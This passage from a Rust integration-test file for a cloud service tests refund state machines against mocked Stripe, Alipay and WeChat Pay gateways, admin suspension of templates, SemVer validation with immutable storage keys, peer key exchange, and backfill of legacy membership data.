            .await
            .unwrap();
        assert_eq!(
            me_after["relay_topup_bytes"].as_i64().unwrap(),
            db::ONE_TB_BYTES,
            "Order B's full 1 TiB MUST stay untouched after refunding partially-used Order A"
        );

        // 6. Double-refunding Order A is idempotent and does NOT double-deduct from B
        let ref_a_dup: serde_json::Value = client
            .post(format!("{base}/v1/admin/orders/{ord_a}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ref_a_dup["refunded"], false);

        let me_dup: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_dup["relay_topup_bytes"].as_i64().unwrap(), db::ONE_TB_BYTES);

        handle.abort();
    }

    #[tokio::test]
    async fn iss13_upstream_refund_state_machine_handles_failure_pending_webhook_success_and_sandbox() {
        use crate::payment_providers::test_keys::{
            MERCHANT_PKCS8_PRIV, MERCHANT_SPKI_PUB, PLATFORM_PKCS8_PRIV, PLATFORM_SPKI_PUB,
        };
        use axum::routing::post as axum_post;
        use std::sync::atomic::{AtomicU8, Ordering};

        // 0 = return 500 error, 1 = return pending, 2 = return succeeded
        let stripe_mode = Arc::new(AtomicU8::new(0));
        let stripe_mode_ref = stripe_mode.clone();
        let api_v3_key = "wpmmcc_wechat_v3_key_32bytes_ok!";

        let mock_upstream = Router::new()
            .route(
                "/v1/checkout/sessions",
                axum_post(|| async {
                    Json(serde_json::json!({
                        "id": "cs_ref_01",
                        "url": "https://checkout.stripe.com/pay/cs_ref_01"
                    }))
                }),
            )
            .route(
                "/v1/refunds",
                axum_post(move |headers: axum::http::HeaderMap, body: String| {
                    let mode = stripe_mode_ref.load(Ordering::SeqCst);
                    async move {
                        assert!(
                            headers
                                .get("Idempotency-Key")
                                .and_then(|v| v.to_str().ok())
                                .is_some_and(|k| k.starts_with("ref_ord_"))
                        );
                        assert!(body.contains("payment_intent=pi_ref_01"));
                        match mode {
                            0 => (
                                StatusCode::INTERNAL_SERVER_ERROR,
                                Json(serde_json::json!({ "error": { "message": "gateway down" } })),
                            ),
                            1 => (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_stripe_pending_01",
                                    "status": "pending"
                                })),
                            ),
                            _ => (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "id": "re_stripe_ok_01",
                                    "status": "succeeded"
                                })),
                            ),
                        }
                    }
                }),
            )
            .route(
                "/alipay/gateway.do",
                axum_post(|body: String| async move {
                    let params = parse_form_urlencoded(&body);
                    let method = params.get("method").map(String::as_str).unwrap_or("");
                    let sign = params.get("sign").cloned().unwrap_or_default();
                    let content = params
                        .iter()
                        .filter(|(k, v)| k.as_str() != "sign" && !v.is_empty())
                        .map(|(k, v)| format!("{k}={v}"))
                        .collect::<Vec<_>>()
                        .join("&");
                    payment_providers::rsa_sha256_verify_b64(
                        MERCHANT_SPKI_PUB,
                        content.as_bytes(),
                        &sign,
                    )
                    .expect("Alipay RSA2 signature verified");
                    let biz: serde_json::Value =
                        serde_json::from_str(params.get("biz_content").unwrap()).unwrap();
                    if method == "alipay.trade.precreate" {
                        Json(serde_json::json!({
                            "alipay_trade_precreate_response": {
                                "code": "10000",
                                "qr_code": "https://qr.alipay.com/mock"
                            }
                        }))
                    } else {
                        assert_eq!(method, "alipay.trade.refund");
                        assert!(biz["out_request_no"].as_str().unwrap().starts_with("ref_ord_"));
                        Json(serde_json::json!({
                            "alipay_trade_refund_response": {
                                "code": "10000",
                                "msg": "Success",
                                "fund_change": "Y",
                                "trade_no": "ali_refund_202601"
                            }
                        }))
                    }
                }),
            )
            .route(
                "/v3/pay/transactions/native",
                axum_post(|| async {
                    Json(serde_json::json!({ "code_url": "weixin://wxpay/mock" }))
                }),
            )
            .route(
                "/v3/refund/domestic/refunds",
                axum_post(|headers: axum::http::HeaderMap, body: String| async move {
                    let auth = headers
                        .get("Authorization")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("");
                    let rest = auth
                        .strip_prefix("WECHATPAY2-SHA256-RSA2048 ")
                        .expect("WeChat RSA2048 auth");
                    let mut kv = std::collections::BTreeMap::new();
                    for part in rest.split(',') {
                        if let Some((k, v)) = part.trim().split_once('=') {
                            kv.insert(k.trim().to_string(), v.trim().trim_matches('"').to_string());
                        }
                    }
                    let canonical = format!(
                        "POST\n/v3/refund/domestic/refunds\n{}\n{}\n{body}\n",
                        kv["timestamp"], kv["nonce_str"]
                    );
                    payment_providers::rsa_sha256_verify_b64(
                        MERCHANT_SPKI_PUB,
                        canonical.as_bytes(),
                        &kv["signature"],
                    )
                    .expect("WeChat refund RSA2048 signature verified");
                    let val: serde_json::Value = serde_json::from_str(&body).unwrap();
                    assert_eq!(val["amount"]["currency"], "CNY");
                    Json(serde_json::json!({
                        "refund_id": "503000099920261130",
                        "out_refund_no": val["out_refund_no"],
                        "status": "PROCESSING"
                    }))
                }),
            );

        let gw_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let gw_addr = gw_listener.local_addr().unwrap();
        let gw_srv = tokio::spawn(async move {
            let _ = axum::serve(gw_listener, mock_upstream).await;
        });

        let dir = TempDir::new("iss13-refund-sm");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_stripe_config(
            Some("sk_test_refund".into()),
            Some(format!("http://{gw_addr}")),
        )
        .with_alipay_rsa2_config(
            Some(format!("http://{gw_addr}/alipay/gateway.do")),
            Some("2026000199998888".into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            None,
        )
        .with_wechat_pay_v3_config(
            Some(format!("http://{gw_addr}")),
            Some("1900009999".into()),
            Some("wx9999888877776666".into()),
            Some("SER_REF_01".into()),
            Some(api_v3_key.into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            None,
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "refundsm@pay.test", false).await;

        // 1. Create & pay Stripe order with provider_trade_no = pi_ref_01
        let stripe_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let stripe_ord = stripe_chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &stripe_ord, Some("pi_ref_01")).await;

        // 1a. Upstream Stripe returns 500 -> Admin gets 502, order stays `paid`, entitlement NOT revoked!
        let fail_resp = client
            .post(format!("{base}/v1/admin/orders/{stripe_ord}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .json(&serde_json::json!({ "reason": "test failure" }))
            .send()
            .await
            .unwrap();
        assert_eq!(fail_resp.status(), StatusCode::BAD_GATEWAY);
        let fail_json: serde_json::Value = fail_resp.json().await.unwrap();
        assert_eq!(fail_json["order_status"], "paid");
        assert_eq!(fail_json["refund_channel_status"], "failed");
        assert_eq!(fail_json["refund_request_id"], format!("ref_{stripe_ord}"));

        let me_still_paid: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_still_paid["is_paid_member"], true);

        // 1b. Upstream Stripe returns `pending` -> Admin gets 202, order moves to `refund_pending`, membership still active until confirmed
        stripe_mode.store(1, Ordering::SeqCst);
        let pend_resp = client
            .post(format!("{base}/v1/admin/orders/{stripe_ord}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(pend_resp.status(), StatusCode::ACCEPTED);
        let pend_json: serde_json::Value = pend_resp.json().await.unwrap();
        assert_eq!(pend_json["status"], "refund_pending");
        assert_eq!(pend_json["refund_channel_status"], "pending");
        assert_eq!(pend_json["refund_provider_id"], "re_stripe_pending_01");

        let me_pending: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_pending["is_paid_member"], true);

        // 1c. Stripe async `refund.updated` (`succeeded`) finalizes `refund_pending` -> `refunded` + revokes membership!
        let now_ts = Utc::now().timestamp();
        let ref_upd_body = serde_json::to_vec(&serde_json::json!({
            "id": "evt_ref_upd_01",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_stripe_pending_01",
                    "status": "succeeded",
                    "payment_intent": "pi_ref_01"
                }
            }
        }))
        .unwrap();
        let wh_ok = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &ref_upd_body),
            )
            .header("Content-Type", "application/json")
            .body(ref_upd_body)
            .send()
            .await
            .unwrap();
        assert!(wh_ok.status().is_success());

        let me_revoked: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_revoked["is_paid_member"], false);

        // 2. Immediate Success via Alipay RSA2 refund
        let ali_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "alipay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ali_ord = ali_chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ali_ord, Some("ali_trade_01")).await;

        let ali_ref_resp = client
            .post(format!("{base}/v1/admin/orders/{ali_ord}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(ali_ref_resp.status(), StatusCode::OK);
        let ali_ref_json: serde_json::Value = ali_ref_resp.json().await.unwrap();
        assert_eq!(ali_ref_json["status"], "refunded");
        assert_eq!(ali_ref_json["refund_channel_status"], "succeeded");
        assert_eq!(ali_ref_json["refund_provider_id"], "ali_refund_202601");

        // 3. WeChat Pay v3 PROCESSING -> encrypted REFUND.SUCCESS webhook confirmation
        let wx_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "wechat_pay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let wx_ord = wx_chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &wx_ord, Some("wx_tx_01")).await;

        let wx_ref_resp = client
            .post(format!("{base}/v1/admin/orders/{wx_ord}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert_eq!(wx_ref_resp.status(), StatusCode::ACCEPTED);
        let wx_ref_json: serde_json::Value = wx_ref_resp.json().await.unwrap();
        assert_eq!(wx_ref_json["status"], "refund_pending");

        // Deliver encrypted WeChat v3 REFUND.SUCCESS webhook
        let wx_ref_plain = serde_json::to_vec(&serde_json::json!({
            "out_trade_no": wx_ord,
            "out_refund_no": format!("ref_{wx_ord}"),
            "refund_id": "503000099920261130",
            "refund_status": "SUCCESS"
        }))
        .unwrap();
        let wx_ct = payment_providers::wechat_aead_aes_256_gcm_encrypt(
            api_v3_key,
            "refnonce1234",
            "refund",
            &wx_ref_plain,
        )
        .unwrap();
        let wx_ref_env = serde_json::to_vec(&serde_json::json!({
            "id": "EV-WX-REF-01",
            "event_type": "REFUND.SUCCESS",
            "resource": {
                "algorithm": "AEAD_AES_256_GCM",
                "ciphertext": wx_ct,
                "associated_data": "refund",
                "nonce": "refnonce1234"
            }
        }))
        .unwrap();
        let mut wx_ref_msg = format!("{now_ts}\nrefhdrnonce\n").into_bytes();
        wx_ref_msg.extend_from_slice(&wx_ref_env);
        wx_ref_msg.push(b'\n');
        let wx_ref_sig =
            payment_providers::rsa_sha256_sign_b64(PLATFORM_PKCS8_PRIV, &wx_ref_msg).unwrap();
        let wx_wh_done = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "refhdrnonce")
            .header("Wechatpay-Signature", wx_ref_sig)
            .header("Wechatpay-Serial", "PLAT_SERIAL_01")
            .header("Content-Type", "application/json")
            .body(wx_ref_env)
            .send()
            .await
            .unwrap();
        assert!(wx_wh_done.status().is_success());

        let me_final: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_final["is_paid_member"], false);

        // 4. Sandbox order explicitly reports `sandbox_ledger_only`
        let sb_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sb_ord = sb_chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &sb_ord, None).await;
        let sb_ref: serde_json::Value = client
            .post(format!("{base}/v1/admin/orders/{sb_ord}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(sb_ref["status"], "refunded");
        assert_eq!(sb_ref["refund_channel_status"], "sandbox_ledger_only");

        handle.abort();
        gw_srv.abort();
    }

    #[tokio::test]
    async fn iss15_admin_suspended_template_blocks_author_publish_until_admin_unsuspends() {
        let (_dir, _state, base, handle) = spawn_cloud("iss15-suspend-lock").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "author@iss15.test", true).await;
        let pkg_v1 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v1")]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "locked-tpl",
                "name": "Locked Template",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg_v1)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        // Admin suspends template
        let susp = client
            .post(format!("{base}/v1/admin/templates/{tpl_id}/suspend"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap();
        assert!(susp.status().is_success());

        // Author CANNOT self-unban by publishing a clean new version -> MUST get 403 Forbidden!
        let pkg_v2 = make_spec_tplpkg("web", vec![("scaffold/README.md", b"v2 clean")]);
        let author_bypass = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "changelog": "trying to bypass suspend",
                "tplpkg_b64": B64.encode(&pkg_v2)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(author_bypass.status(), StatusCode::FORBIDDEN);

        // Unauthorized caller cannot unsuspend
        let bad_unsusp = client
            .post(format!("{base}/v1/admin/templates/{tpl_id}/unsuspend"))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_unsusp.status(), StatusCode::UNAUTHORIZED);

        // Admin unsuspends template -> status active + audit log `admin.template.unsuspend`
        let unsusp: serde_json::Value = client
            .post(format!("{base}/v1/admin/templates/{tpl_id}/unsuspend"))
            .header("X-Admin-Secret", "admin_sec")
            .header("X-Admin-Actor", "trust-safety-1")
            .json(&serde_json::json!({ "reason": "appeal approved" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(unsusp["ok"], true);
        assert_eq!(unsusp["status"], "active");

        let logs: serde_json::Value = client
            .get(format!("{base}/v1/admin/audit-logs"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert!(
            logs["audit_logs"]
                .as_array()
                .unwrap()
                .iter()
                .any(|l| l["action"] == "admin.template.unsuspend" && l["target_id"] == tpl_id)
        );

        // Now author can publish v1.1.0 cleanly!
        let ok_v2 = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.1.0",
                "changelog": "post-appeal release",
                "tplpkg_b64": B64.encode(&pkg_v2)
            }))
            .send()
            .await
            .unwrap();
        assert!(ok_v2.status().is_success());

        handle.abort();
    }

    #[tokio::test]
    async fn iss16_strict_semver_and_immutable_content_addressed_template_object_keys() {
        let (_dir, state, base, handle) = spawn_cloud("iss16-semver-keys").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_uid, tok) = register_and_pay(&client, &base, "semver@iss16.test", true).await;
        let pkg_a = make_spec_tplpkg("web", vec![("scaffold/README.md", b"build-1-bytes")]);
        let pkg_b = make_spec_tplpkg("web", vec![("scaffold/README.md", b"build-2-bytes")]);
        let pkg_c = make_spec_tplpkg("web", vec![("scaffold/README.md", b"duplicate-overwrite-try")]);

        // 1. Invalid SemVer strings MUST be rejected 400 Bad Request
        for invalid in ["1.0.0_build.1", "01.0.0", "v1.0.0", "1.0", "../1.0.0"] {
            let bad = client
                .post(format!("{base}/v1/templates"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({
                    "slug": "bad-ver",
                    "name": "Bad Version",
                    "profile": "web",
                    "visibility": "free_public",
                    "version": invalid,
                    "tplpkg_b64": B64.encode(&pkg_a)
                }))
                .send()
                .await
                .unwrap();
            assert_eq!(
                bad.status(),
                StatusCode::BAD_REQUEST,
                "invalid SemVer `{invalid}` should return 400"
            );
        }

        // 2. Publish 1.0.0+1 (bytes A), acquire its signed CDN URL
        let pub_a: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "immutable-tpl",
                "name": "Immutable Template",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0+1",
                "tplpkg_b64": B64.encode(&pkg_a)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_a["template_id"].as_str().unwrap().to_string();

        let acq_a: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let dl_a = acq_a["download_url"].as_str().unwrap().to_string();

        // 3. Reject an invalid version and a build-only bump, then publish a patch upgrade.
        let bad_v = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.0.0_build.2",
                "tplpkg_b64": B64.encode(&pkg_b)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(bad_v.status(), StatusCode::BAD_REQUEST);

        let build_only = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.0.0+2",
                "tplpkg_b64": B64.encode(&pkg_b)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(build_only.status(), StatusCode::CONFLICT);
        let pub_b = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.0.1+2",
                "tplpkg_b64": B64.encode(&pkg_b)
            }))
            .send()
            .await
            .unwrap();
        assert!(pub_b.status().is_success());

        // 4. Duplicate 1.0.0+1 attempt returns 409 and MUST NOT overwrite historical bytes A!
        let dup_a = client
            .post(format!("{base}/v1/templates/{tpl_id}/versions"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "version": "1.0.0+1",
                "tplpkg_b64": B64.encode(&pkg_c)
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(dup_a.status(), StatusCode::CONFLICT);

        // 5. Historical 1.0.0+1 bytes A and new 1.0.1+2 bytes B remain under immutable UUID keys.
        let got_a = client
            .get(format!("{base}{dl_a}"))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
        assert_eq!(got_a.as_ref(), pkg_a.as_slice());

        let acq_b: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let got_b = client
            .get(format!("{base}{}", acq_b["download_url"].as_str().unwrap()))
            .send()
            .await
            .unwrap()
            .bytes()
            .await
            .unwrap();
        assert_eq!(got_b.as_ref(), pkg_b.as_slice());

        let paths: Vec<String> = {
            let conn = state.db.conn.lock().unwrap();
            let mut stmt = conn
                .prepare("SELECT file_path FROM template_versions WHERE template_id = ?1")
                .unwrap();
            stmt.query_map(params![tpl_id], |r| r.get::<_, String>(0))
                .unwrap()
                .map(|r| r.unwrap())
                .collect()
        };
        assert_eq!(paths.len(), 2);
        assert_ne!(paths[0], paths[1]);
        for p in &paths {
            assert!(
                p.contains(&format!("templates/{tpl_id}/ver_")) && p.ends_with(".tplpkg"),
                "expected immutable content-addressed key path, got: {p}"
            );
        }

        handle.abort();
    }

    #[tokio::test]
    async fn iss17_rendezvous_exchanges_peer_public_keys() {
        let (_dir, _state, base, handle) = spawn_cloud("iss17-rendezvous-pk").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (u1, tok1) = register_and_pay(&client, &base, "peer1@iss17.test", true).await;
        let (u2, tok2) = register_and_pay(&client, &base, "peer2@iss17.test", true).await;

        let sp: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({ "name": "E2EE Peer Keys" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        assert_eq!(
            invite_and_accept_member(&client, &base, &sp_id, &tok1, "peer2@iss17.test", &tok2)
                .await,
            StatusCode::OK
        );

        // Peer 1 registers its Ed25519 public_key_b64
        let pk1 = B64.encode(b"peer1_ed25519_pubkey_32bytes_001");
        let pk2 = B64.encode(b"peer2_ed25519_pubkey_32bytes_002");

        let r1: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({
                "node_id": "node_1",
                "direct_addrs": ["127.0.0.1:9001"],
                "public_key_b64": pk1
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r1["ok"], true);

        // Peer 2 registers its public_key_b64 and inspects Peer 1's key
        let r2: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({
                "node_id": "node_2",
                "direct_addrs": ["127.0.0.1:9002"],
                "public_key_b64": pk2
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let peers = r2["peers"].as_array().unwrap();
        assert_eq!(peers.len(), 2);
        let p1 = peers.iter().find(|p| p["user_id"] == u1).unwrap();
        let p2 = peers.iter().find(|p| p["user_id"] == u2).unwrap();
        assert_eq!(p1["public_key_b64"], pk1);
        assert_eq!(p2["public_key_b64"], pk2);

        // Re-announcing without public_key_b64 preserves previously stored public_key_b64
        let r1_again: serde_json::Value = client
            .post(format!("{base}/v1/shared-projects/{sp_id}/rendezvous"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({
                "node_id": "node_1",
                "direct_addrs": ["127.0.0.1:9011"]
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let p1_again = r1_again["peers"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["user_id"] == u1)
            .unwrap();
        assert_eq!(p1_again["public_key_b64"], pk1);

        handle.abort();
    }

    fn build_alipay_signed_form(
        mut params: std::collections::BTreeMap<String, String>,
    ) -> Vec<(String, String)> {
        use crate::payment_providers::test_keys::PLATFORM_PKCS8_PRIV;
        let content = payment_providers::alipay_notify_sign_content(&params);
        let sig = payment_providers::rsa_sha256_sign_b64(PLATFORM_PKCS8_PRIV, content.as_bytes())
            .unwrap();
        params.insert("sign_type".to_string(), "RSA2".to_string());
        params.insert("sign".to_string(), sig);
        params.into_iter().collect()
    }

    fn build_wechat_v3_signed_envelope(
        api_v3_key: &str,
        event_type: &str,
        aad: &str,
        aead_nonce: &str,
        resource_json: &serde_json::Value,
        now_ts: i64,
        hdr_nonce: &str,
    ) -> (Vec<u8>, String) {
        use crate::payment_providers::test_keys::PLATFORM_PKCS8_PRIV;
        let plain = serde_json::to_vec(resource_json).unwrap();
        let ct = payment_providers::wechat_aead_aes_256_gcm_encrypt(
            api_v3_key, aead_nonce, aad, &plain,
        )
        .unwrap();
        let env = serde_json::to_vec(&serde_json::json!({
            "id": format!("EV-WX-{}", Uuid::new_v4().simple()),
            "event_type": event_type,
            "resource_type": "encrypt-resource",
            "resource": {
                "algorithm": "AEAD_AES_256_GCM",
                "ciphertext": ct,
                "associated_data": aad,
                "nonce": aead_nonce
            }
        }))
        .unwrap();
        let mut msg = format!("{now_ts}\n{hdr_nonce}\n").into_bytes();
        msg.extend_from_slice(&env);
        msg.push(b'\n');
        let sig = payment_providers::rsa_sha256_sign_b64(PLATFORM_PKCS8_PRIV, &msg).unwrap();
        (env, sig)
    }

    #[tokio::test]
    async fn r10_legacy_membership_and_topup_preserved_on_renewal_and_startup_backfill() {
        let (_dir, state, base, handle) = spawn_cloud("r10-legacy-backfill").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        // Register user WITHOUT paying via new ledger, then seed legacy memberships (730d) & relay_quotas (topup=222222) directly.
        let (uid, tok) = register_and_pay(&client, &base, "legacy@r10.test", false).await;
        {
            let conn = state.db.conn.lock().unwrap();
            let now = Utc::now();
            let exp_730 = (now + chrono::Duration::days(730)).to_rfc3339();
            let now_str = now.to_rfc3339();
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at)
                 VALUES (?1, 'active', ?2, ?3)",
                params![uid, exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at)
                 VALUES (?1, 500000, 222222, 100, ?2)
                 ON CONFLICT(user_id) DO UPDATE SET
                   included_remaining_bytes = 500000,
                   topup_remaining_bytes = 222222,
                   total_used_bytes = 100,
                   updated_at = ?2",
                params![uid, now_str],
            )
            .unwrap();
            // Confirm ledger tables have ZERO rows for this legacy user.
            let g_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM membership_grants WHERE user_id = ?1",
                    params![uid],
                    |r| r.get(0),
                )
                .unwrap();
            let b_cnt: i64 = conn
                .query_row(
                    "SELECT COUNT(*) FROM quota_topup_batches WHERE user_id = ?1",
                    params![uid],
                    |r| r.get(0),
                )
                .unwrap();
            assert_eq!(g_cnt, 0);
            assert_eq!(b_cnt, 0);
        }

        // 1. User buys annual membership -> expiry MUST become ~1095 days (730 + 365), NOT 365!
        let chk_mem: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        settle_order_internal(&client, &base, chk_mem["order_id"].as_str().unwrap(), None).await;

        let me_after_mem: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_after_mem["is_paid_member"], true);
        let exp_dt = chrono::DateTime::parse_from_rfc3339(
            me_after_mem["membership_expires_at"].as_str().unwrap(),
        )
        .unwrap()
        .with_timezone(&Utc);
        let rem_days = (exp_dt - Utc::now()).num_days();
        assert!(
            (1093..=1096).contains(&rem_days),
            "expected ~1095 days (730 legacy + 365 renewal), got {rem_days}"
        );
        // K01: Chained annual-cycle windowing preserves Year 1's active remaining quota (500,000B);
        // early renewal queues Year 2's fresh 1 TB for when Year 1 expires instead of stacking!
        assert_eq!(
            me_after_mem["relay_included_bytes"].as_i64().unwrap(),
            500_000
        );

        // 2. User buys 1TB top-up -> topup_remaining_bytes MUST be ONE_TB_BYTES + 222222 (old balance NEVER lost)!
        let chk_top: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "relay_topup_1tb_3usd", "provider": "sandbox" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        settle_order_internal(&client, &base, chk_top["order_id"].as_str().unwrap(), None).await;

        let me_after_top: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(
            me_after_top["relay_topup_bytes"].as_i64().unwrap(),
            db::ONE_TB_BYTES + 222_222
        );

        // 3. Startup backfill on upgrading a legacy SQLite file is idempotent across re-opens.
        let upg_dir = TempDir::new("r10-startup-upg");
        let upg_path = upg_dir.0.join("pre0004.sqlite");
        {
            let conn = rusqlite::Connection::open(&upg_path).unwrap();
            let now = Utc::now();
            let now_str = now.to_rfc3339();
            let exp_730 = (now + chrono::Duration::days(730)).to_rfc3339();
            conn.execute_batch(
                "CREATE TABLE users (id TEXT PRIMARY KEY, email TEXT NOT NULL UNIQUE, password_hash TEXT NOT NULL, created_at TEXT NOT NULL);
                 CREATE TABLE memberships (user_id TEXT PRIMARY KEY REFERENCES users(id), status TEXT NOT NULL, expires_at TEXT NOT NULL, updated_at TEXT NOT NULL);
